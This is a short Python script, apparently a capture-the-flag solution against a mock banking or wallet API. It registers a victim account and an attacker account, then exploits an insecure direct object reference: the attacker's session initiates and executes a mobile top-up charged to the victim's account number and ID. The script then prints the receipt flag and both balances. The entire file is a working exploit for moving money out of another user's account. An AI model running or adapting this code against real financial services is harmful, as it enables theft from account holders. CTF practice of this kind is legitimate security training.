import sys, json, random
from vbclient import VB
base = sys.argv[1]
def mk():
    vb = VB(base); vb.handshake()
    u = 'sayf%d' % random.randint(100000, 999999)
    mob = '01' + ''.join(random.choice('0123456789') for _ in range(9))
    vb.post('register', {'username': u, 'email': u+'@t.local', 'mobile': mob, 'password': 'Passw0rd123!'})
    vb.post('login', {'email': u+'@t.local', 'password': 'Passw0rd123!'})
    return vb, vb.get('profile')['profile']

victim_vb, victim = mk()
atk_vb, atk = mk()
print('victim acct', victim['account_no'], victim['account_id'], 'bal', victim['balance'])
print('attacker acct', atk['account_no'], atk['account_id'], 'bal', atk['balance'])

# attacker initializes topup sourcing victim's account
i = atk_vb.post('topup/initialize', {'account_no':victim['account_no'],'account_id':victim['account_id'],'mobile_no':atk['mobile'],'amount':500,'operator':'NIMBUS'})
print('IDOR init', json.dumps(i)[:300])
tid = i.get('transaction_id')
if tid:
    x = atk_vb.post('topup/execute', {'transaction_id':tid,'recharge_mobile_no':atk['mobile']})
    print('IDOR exec', json.dumps(x)[:300])
    ref = x.get('receipt_ref') or tid
    rc = atk_vb.get('transactions/'+ref).get('receipt', {})
    print('FLAG', rc.get('flag'))
print('victim bal after', victim_vb.get('profile')['profile']['balance'])
print('attacker bal after', atk_vb.get('profile')['profile']['balance'])
